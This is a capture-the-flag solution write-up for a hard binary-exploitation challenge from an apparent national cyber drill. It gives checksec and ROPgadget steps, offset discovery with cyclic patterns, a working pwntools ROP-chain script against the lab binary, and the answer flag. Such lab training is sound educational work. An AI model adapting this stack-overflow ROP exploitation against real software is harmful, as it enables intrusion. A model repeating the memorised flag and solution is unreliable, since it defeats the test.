# Solution — 07-pwn / hard

**Given to you:** `problem/07-pwn/hard/` → `problem.md`, `pwn3`

### Step 1 — Copy the provided binary into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
cp problem/07-pwn/hard/pwn3 lab/workspace/
```

### Step 2 — Start the lab and open a shell inside it

**Command**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace
chmod +x pwn3
```

### Step 3 — Check protections (checksec)

**Command**
```bash
checksec --file=pwn3
```

**Expected output**
```
No canary found   NX enabled   No PIE
```

### Step 4 — Find the gadgets (ROPgadget)

**Command**
```bash
ROPgadget --binary pwn3 | grep -E 'pop rdi ; ret$'
ROPgadget --binary pwn3 | grep -E ': ret$' | head -1
```

**Expected output**
```
0x0000000000401156 : pop rdi ; ret
0x0000000000401016 : ret
```

### Step 5 — Find win() and the offset

**Command**
```bash
nm pwn3 | grep -iw win
python3 -c "from pwn import cyclic; import sys; sys.stdout.buffer.write(cyclic(120))" > cyc.bin
gdb -q -batch -ex 'run < cyc.bin' -ex 'x/8bx $rsp' pwn3
python3 -c "from pwn import cyclic_find; print(cyclic_find(b'saaa'))"
```

**Expected output**
```
0000000000401158 T win
...
0x7fff...:	0x73 0x61 0x61 0x61 ...     ("saaa...")
72
```
`win` is at `0x401158`, offset to the return address is `72`.

### Step 6 — Build the ROP chain with pwntools

Save as `solve.py`:
```python
from pwn import *
context.update(arch="amd64", log_level="error")
e = ELF("./pwn3")

pop_rdi = 0x401156        # pop rdi ; ret
ret     = 0x401016        # ret (stack alignment)
win     = e.symbols["win"]

chain  = b"A"*72
chain += p64(pop_rdi) + p64(0xdeadbeef)   # rdi = magic code
chain += p64(ret)                         # 16-byte alignment before win's printf
chain += p64(win)

p = process("./pwn3")
p.sendline(chain)
print(p.recvall(timeout=2).decode(errors="replace"))
```

**Command**
```bash
python3 solve.py | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{r0p_p0p_rd1_t0_w1n}
```

### Flag

```
NCD2026{r0p_p0p_rd1_t0_w1n}
```
